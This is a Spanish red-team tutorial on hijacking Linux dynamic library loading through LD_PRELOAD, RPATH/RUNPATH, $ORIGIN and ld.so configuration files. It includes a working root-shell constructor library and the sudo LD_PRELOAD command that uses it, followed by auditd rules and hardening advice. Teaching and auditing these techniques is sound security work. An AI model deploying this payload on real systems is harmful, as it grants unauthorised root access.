---
title: "Hijacking de Ejecución en Linux: LD_PRELOAD, RPATH/RUNPATH y Abuso de Carga Dinámica"
categories: [Ciberseguridad, Red Team]
tags: [Linux, Red Team, LD_PRELOAD, RPATH, Escalada, OpSec]
date: 2027-01-07
published: true
page_id: 44
---

{% assign _026_enum_ofensiva = site.posts | where: "page_id", 26 | first %}
{% assign _028_escalada_priv = site.posts | where: "page_id", 28 | first %}
{% assign _031_evasion_deteccion_opsec = site.posts | where: "page_id", 31 | first %}
{% assign _039_capabilities_namespaces = site.posts | where: "page_id", 39 | first %}

Cuando un binario Linux no tiene permisos de escritura y las tareas programadas (`cron`/`systemd`) están limpias, todavía queda una capa muy potente antes de rendirse: **cómo resuelve e inyecta sus bibliotecas compartidas (`.so`) en tiempo de ejecución**.

El *dynamic linker* (`ld-linux.so`) sigue un orden definido para localizar dependencias. Si un binario fue compilado con un `RPATH` o `RUNPATH` inseguro, si `sudo` preserva `LD_PRELOAD`, o si existe una ruta escribible en `/etc/ld.so.conf.d/`, **puede ser posible ejecutar código antes de que empiece `main()`**. En este manual de campo vemos la mecánica interna, cómo auditar binarios con seguridad (`readelf`, `LD_DEBUG=libs`, `strace`), los vectores reales de abuso, el efecto de `AT_SECURE` y cómo detectarlo con `auditd`.

> **Aviso de laboratorio:** Todas las pruebas y comandos de este artículo deben ejecutarse únicamente en entornos propios, laboratorios controlados o sistemas con autorización explícita por escrito.

### 📋 Ficha Técnica

| Atributo | Detalle |
| :--- | :--- |
| **Entorno** | GNU/Linux (`glibc` / `ld-linux.so`) |
| **Herramientas** | `readelf`, `objdump`, `strace`, `ld.so`, `gcc`, `auditd` |
| **Enfoque** | Orden de resolución en `ld-linux.so`, `LD_DEBUG=libs`, `LD_PRELOAD`, `RPATH`/`RUNPATH`, `$ORIGIN`, `/etc/ld.so.preload` y mitigación `AT_SECURE` |
| **Relación** | Complementa Enumeración (`#026`), Escalada (`#028`), OpSec (`#031`) y Capabilities (`#039`) |

## Índice

* [1. Orden real de resolución en `ld-linux.so`](#orden-resolucion)
* [2. Auditoría segura de binarios (`readelf`, `LD_DEBUG=libs` y `strace`)](#auditoria-binarios)
* [3. Abuso de `LD_PRELOAD` (y el caso clásico de `sudo`)](#ld-preload)
* [4. Abuso de `RPATH`, `RUNPATH` y `$ORIGIN`](#rpath-runpath)
* [5. Abuso de `/etc/ld.so.conf.d/` y `/etc/ld.so.preload`](#ld-config)
* [6. Cómo `AT_SECURE` frena estas técnicas en binarios SUID](#at-secure)
* [7. Detección (`auditd`) y *hardening*](#deteccion-hardening)
* [8. Matriz rápida de diagnóstico](#matriz-diagnostico)

<br>

---

<div id="orden-resolucion"></div>

## 1. Orden real de resolución en `ld-linux.so`

Cuando ejecutas un binario ELF enlazado dinámicamente, `ld-linux.so` busca cada librería compartida (`.so`) en este orden aproximado:

1. **`LD_PRELOAD`:** bibliotecas especificadas explícitamente por el usuario (se cargan *antes* que cualquier otra).
2. **`DT_RPATH`:** ruta embebida en el binario en tiempo de compilación (**solo se usa si no existe `DT_RUNPATH`**).
3. **`LD_LIBRARY_PATH`:** variable de entorno con directorios adicionales de búsqueda.
4. **`DT_RUNPATH`:** reemplazo moderno de `RPATH`, evaluado *después* de `LD_LIBRARY_PATH`.
5. **Caché global (`/etc/ld.so.cache`):** generada por `ldconfig` a partir de `/etc/ld.so.conf.d/`.
6. **Rutas por defecto:** `/lib`, `/usr/lib` (y variantes `x86_64-linux-gnu` / `lib64`).

<br>

---

<div id="auditoria-binarios"></div>

## 2. Auditoría segura de binarios (`readelf`, `LD_DEBUG=libs` y `strace`)

Como complemento a <a href="{{ _026_enum_ofensiva.url }}">Enumeración Ofensiva y Reconocimiento de Bajo Ruido en Linux</a>, evita usar `ldd` a ciegas sobre binarios no confiables (en algunos casos puede ejecutar el propio binario); prioriza **`readelf`**, **`LD_DEBUG=libs`** y **`strace`**:

```bash
# Inspeccionar NEEDED, RPATH y RUNPATH de forma 100% estática y segura
❯ readelf -d /usr/local/bin/app_interna | grep -E '(NEEDED|RPATH|RUNPATH)'

# Ver paso a paso qué rutas prueba ld-linux.so al cargar las librerías (en binarios no SUID)
❯ LD_DEBUG=libs /usr/local/bin/app_interna 2>&1 | head -n 40

# Comprobar rutas de búsqueda de librerías que fallan (ENOENT) en tiempo real
❯ strace -e trace=openat /usr/local/bin/app_interna 2>&1 | grep '\.so' | grep ENOENT

# Revisar si alguna configuración en /etc/ld.so.conf.d apunta a una ruta escribible
❯ cat /etc/ld.so.conf /etc/ld.so.conf.d/* 2>/dev/null
```

> **Tip operativo:** `LD_DEBUG=libs` es especialmente útil para entender *por qué* un binario carga una librería desde una ruta inesperada sin tener que adivinar las reglas de `glibc`.

<br>

---

<div id="ld-preload"></div>

## 3. Abuso de `LD_PRELOAD` (y el caso clásico de `sudo`)

Si `sudo -l` muestra `env_keep+=LD_PRELOAD` junto con un binario que puedes ejecutar como `root`, existe una condición relevante para inyectar una librería: el valor debe llegar al proceso dinámico bajo una política que realmente preserve esa variable. El impacto debe validarse en el laboratorio, como se explica en <a href="{{ _028_escalada_priv.url }}">Escalada de Privilegios en Linux</a>:

```c
// /tmp/shell.c — Constructor ELF que se ejecuta antes que main()
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor))
void init(void) {
    unsetenv("LD_PRELOAD");
    setresuid(0, 0, 0);
    setresgid(0, 0, 0);
    system("/bin/sh");
}
```

Compilación y ejecución en laboratorio:

```bash
# Compilar como librería compartida sin enlazar dependencias innecesarias
❯ gcc -fPIC -shared -o /tmp/shell.so /tmp/shell.c -nostartfiles

# Invocar el binario permitido por sudo preservando LD_PRELOAD
❯ sudo LD_PRELOAD=/tmp/shell.so <binario_permitido>
```

*(Nota: si el binario no se ejecuta vía `sudo` sino en un proceso propio o un script que hereda `LD_PRELOAD`, el mismo constructor permite inyectar código sin modificar el binario original en disco).*

<br>

---

<div id="rpath-runpath"></div>

## 4. Abuso de `RPATH`, `RUNPATH` y `$ORIGIN`

Muchos binarios compilados internamente en empresas incluyen rutas relativas (`.`, `../lib`) o rutas temporales (`/opt/build/lib`) en `RPATH` o `RUNPATH`:

* **Rutas escribibles o inexistentes (`ENOENT`):** si el binario corre con privilegios (por ejemplo vía `cron` o `systemd` como `root`) y busca `libcustom.so` primero en una ruta escribible por tu usuario, basta con colocar tu `.so` compilado con el mismo nombre y el *constructor* anterior.
* **Diferencia práctica:** un `DT_RPATH` se busca antes que `LD_LIBRARY_PATH` y puede propagarse a dependencias. Un `DT_RUNPATH` se evalúa después de `LD_LIBRARY_PATH` y no se propaga automáticamente a sus dependencias.
* **Uso de `$ORIGIN`:** el *dynamic linker* expande `$ORIGIN` al directorio donde reside el binario. Si ese directorio es escribible por un usuario no privilegiado, es posible plantar una librería falsa al lado del ejecutable.

<br>

---

<div id="ld-config"></div>

## 5. Abuso de `/etc/ld.so.conf.d/` y `/etc/ld.so.preload`

Además de las variables de entorno y los metadatos del binario, existen dos archivos globales de altísimo impacto:

* **`/etc/ld.so.conf.d/*.conf`:** define los directorios que indexa `ldconfig` en `/etc/ld.so.cache`. Si un directorio incluido aquí es escribible por un usuario estándar (o puedes editar el `.conf` y se ejecuta `ldconfig`), puedes secuestrar la carga de librerías para múltiples binarios del sistema.
* **`/etc/ld.so.preload`:** lista librerías que se cargan **en todos los procesos dinámicos del sistema**, de forma global y persistente. Solo `root` puede escribir en él, por lo que en auditorías se revisa tanto para detectar **compromisos previos** como para validar su integridad defensiva.

<br>

---

<div id="at-secure"></div>

## 6. Cómo `AT_SECURE` frena estas técnicas en binarios SUID

Cuando el kernel ejecuta un binario **SUID**, **SGID** o con *file capabilities* (ver <a href="{{ _039_capabilities_namespaces.url }}">Abuso de Capabilities de Linux y Namespaces</a>), activa el modo **`AT_SECURE`** en el vector auxiliar (`auxv`). En este modo, `ld-linux.so` **ignora automáticamente**:

* `LD_LIBRARY_PATH`
* `LD_DEBUG`
* `LD_PRELOAD` (salvo librerías con bit SUID ubicadas en rutas estándar del sistema)

Sin embargo, **`AT_SECURE` no invalida por sí solo un `RPATH`/`RUNPATH` escribible ni un `/etc/ld.so.conf.d/` mal configurado**, por lo que esos errores de compilación o despliegue pueden seguir siendo explotables incluso en binarios privilegiados.

<br>

---

<div id="deteccion-hardening"></div>

## 7. Detección (`auditd`) y *hardening*

Como repasamos en <a href="{{ _031_evasion_deteccion_opsec.url }}">Evasión de Detección y OpSec en Linux</a>, cargar librerías `.so` desde `/tmp`, `/dev/shm` o `/home` es una anomalía de alta señal:

### Reglas `auditd`

```bash
# Vigilar modificaciones en la configuración del dynamic linker
-w /etc/ld.so.conf -p wa -k ld_config_change
-w /etc/ld.so.conf.d/ -p wa -k ld_config_change
-w /etc/ld.so.preload -p wa -k ld_preload_persist
```

### Prácticas de *hardening*

1. **Nunca añadir `LD_PRELOAD` ni `LD_LIBRARY_PATH` en `env_keep` de `sudoers`.**
2. **Eliminar rutas relativas o temporales en tiempo de compilación:** auditar binarios en CI/CD con `readelf -d` y preferir rutas absolutas de solo lectura (`/usr/lib`, `/opt/app/lib` propiedad de `root`).
3. **Preferir `RUNPATH` sobre `RPATH`:** compilar con `-Wl,--enable-new-dtags` para evitar precedencias heredadas inesperadas.
4. **Restringir permisos en `/etc/ld.so.conf.d/` y en todos los directorios listados dentro de esos archivos.**

<br>

---

<div id="matriz-diagnostico"></div>

## 8. Matriz rápida de diagnóstico

| Vector | Cómo detectarlo | Afectado por `AT_SECURE` | Mitigación principal |
| :--- | :--- | :--- | :--- |
| **`LD_PRELOAD` en `sudo`** | `sudo -l` (`env_keep+=LD_PRELOAD`) | Depende de cómo sudo preserve o filtre la variable | Eliminar `env_keep+=LD_PRELOAD` de `sudoers` y revisar reglas relacionadas. |
| **`RPATH` / `RUNPATH` escribible** | `readelf -d <bin>` + `strace -e openat` | **No** | Compilar sin rutas relativas/temporales y asegurar permisos. |
| **`$ORIGIN` en dir escribible** | `readelf -d <bin>` + `ls -ld <dir>` | **No** | Hacer el directorio del binario propiedad de `root` (`0755`). |
| **`/etc/ld.so.conf.d/` inseguro** | `cat /etc/ld.so.conf.d/*` + permisos | **No** | Rutas de solo lectura y auditoría periódica con `auditd`. |
| **`/etc/ld.so.preload`** | `cat /etc/ld.so.preload` | No (confiado por el sistema) | Vigilar integridad y alertas de escritura en `auditd`. |

# Cierre

Entender el orden real de resolución de **`ld-linux.so`** convierte una auditoría de binarios en algo sistemático: con `readelf -d`, `LD_DEBUG=libs` y una revisión de `sudo -l`, en pocos segundos sabes si existe una vía de *hijacking* sin tocar ni una línea del ejecutable original.
